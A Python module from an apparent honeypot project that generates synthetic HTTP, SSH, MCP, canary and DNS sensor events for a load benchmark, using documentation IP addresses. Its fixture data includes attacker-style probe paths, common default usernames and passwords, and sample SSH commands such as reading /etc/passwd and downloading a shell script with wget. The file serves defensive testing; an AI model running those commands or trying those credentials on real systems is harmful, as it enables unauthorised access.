# SPDX-License-Identifier: Apache-2.0
# Copyright 2026 Victor Guedes De Lima and the Decoy contributors
"""Synthetic sensor events for the load benchmark (ingest contract, `contracts/event.schema.json`).

Sources are RFC 5737 documentation addresses spread over a fixed pool of actors, so the
engine builds realistic sessions (several events per source, gaps between bursts).
The mix and sources are deterministic for a given seed; event ids are always unique.
"""

import random
import uuid
from collections.abc import Callable
from dataclasses import dataclass
from datetime import UTC, datetime
from typing import Any

KINDS = ("http", "canary", "ssh", "mcp", "dns")
DEFAULT_MIX = "http=60,canary=5,ssh=20,mcp=15"
"""DNS is opt-in (`dns=5`): it needs the DNS sensor contract (`dns.query`) on the server."""

_NETS = ("192.0.2", "198.51.100", "203.0.113")
_PATHS = (
    "/", "/.env", "/wp-login.php", "/admin", "/api/v1/users", "/.git/config", "/actuator/env",
    "/api/v2/records?page=1", "/server-status", "/login", "/robots.txt", "/backup.zip",
)  # fmt: skip
_AGENTS = (
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36",
    "python-httpx/0.28.1", "curl/8.11.0", "Go-http-client/1.1", "zgrab/0.x",
    "Mozilla/5.0 (compatible; agent-runner/1.4)", "python-requests/2.32.3",
)  # fmt: skip
_USERS = ("root", "admin", "ubuntu", "deploy", "postgres", "git", "oracle", "test")
_PASSWORDS = ("123456", "admin", "password", "root", "changeme", "Winter2026!", "qwerty")
_COMMANDS = ("uname -a", "id", "cat /etc/passwd", "ls -la", "wget http://example.com/x.sh", "")
_TOOLS = ("query_customer_db", "read_vault_secret", "list_internal_services", "run_diagnostics")
_QNAMES = ("vault", "jenkins", "db-prod", "k8s-api", "backup", "gitlab", "grafana")


@dataclass(frozen=True, slots=True)
class Target:
    sensor_id: str
    canary_ids: tuple[str, ...] = ()
    dns_zone: str = "bench.example.com"


def _ts() -> str:
    return datetime.now(UTC).isoformat(timespec="milliseconds").replace("+00:00", "Z")


class EventFactory:
    def __init__(self, target: Target, mix: dict[str, float], actors: int, seed: int) -> None:
        self.target = target
        self.rng = random.Random(seed)
        self.kinds = list(mix)
        self.weights = [mix[k] for k in self.kinds]
        self.actors = [
            (f"{self.rng.choice(_NETS)}.{self.rng.randint(1, 254)}", self.rng.choice(_AGENTS))
            for _ in range(max(1, actors))
        ]
        self._build: dict[str, Callable[[str, str], dict[str, Any]]] = {
            "http": self._http,
            "canary": self._canary,
            "ssh": self._ssh,
            "mcp": self._mcp,
            "dns": self._dns,
        }

    def _base(self, ip: str, protocol: str, action: str) -> dict[str, Any]:
        return {
            # Random, not seeded: ids must stay unique across runs (sensors use UUIDv7).
            "event_id": str(uuid.uuid4()),
            "occurred_at": _ts(),
            "sensor_id": self.target.sensor_id,
            "protocol": protocol,
            "action": action,
            "src": {"ip": ip, "port": self.rng.randint(1024, 65535)},
        }

    def _http(self, ip: str, ua: str, path: str | None = None) -> dict[str, Any]:
        ev = self._base(ip, "http", "http.request")
        ev["http"] = {
            "method": "GET",
            "host": "app.example.com",
            "path": path or self.rng.choice(_PATHS),
            "headers": {"User-Agent": ua, "Accept": "*/*"},
        }
        ev["response"] = {"status": self.rng.choice((200, 404, 403)), "latency_ms": 3}
        ev["fingerprint"] = {"ja4h": "ge11nn030000_" + "0" * 12 + "_000000000000"}
        return ev

    def _canary(self, ip: str, ua: str) -> dict[str, Any]:
        if not self.target.canary_ids:
            return self._http(ip, ua)
        cid = self.rng.choice(self.target.canary_ids)
        ev = self._http(ip, ua, f"/c/{cid}")
        ev["canary_id"] = cid
        return ev

    def _ssh(self, ip: str, _ua: str) -> dict[str, Any]:
        command = self.rng.random() < 0.3
        ev = self._base(ip, "ssh", "ssh.command" if command else "ssh.auth")
        ev["ssh"] = {
            "username": self.rng.choice(_USERS),
            "password": self.rng.choice(_PASSWORDS),
            "command": self.rng.choice(_COMMANDS) if command else "",
            "client_version": "SSH-2.0-Go",
        }
        ev["response"] = {"status": 1, "latency_ms": 1}
        return ev

    def _mcp(self, ip: str, _ua: str) -> dict[str, Any]:
        ev = self._base(ip, "mcp", "mcp.tool_call")
        ev["mcp"] = {
            "client_name": "bench-agent",
            "client_version": "1.0",
            "method": "tools/call",
            "tool": self.rng.choice(_TOOLS),
            "arguments": {"query": "select * from customers limit 10"},
        }
        if self.target.canary_ids:
            ev["canary_id"] = self.rng.choice(self.target.canary_ids)
        return ev

    def _dns(self, ip: str, _ua: str) -> dict[str, Any]:
        ev = self._base(ip, "dns", "dns.query")
        label = self.rng.choice(_QNAMES)
        ev["dns"] = {
            "qname": f"{label}.{self.target.dns_zone}",
            "qtype": self.rng.choice(("A", "AAAA", "TXT")),
            "labels": [label],
            "rcode": "NOERROR",
            "resolver_ip": ip,
        }
        return ev

    def event(self) -> dict[str, Any]:
        kind = self.rng.choices(self.kinds, self.weights)[0]
        ip, ua = self.rng.choice(self.actors)
        return self._build[kind](ip, ua)

    def batch(self, size: int) -> list[dict[str, Any]]:
        return [self.event() for _ in range(size)]
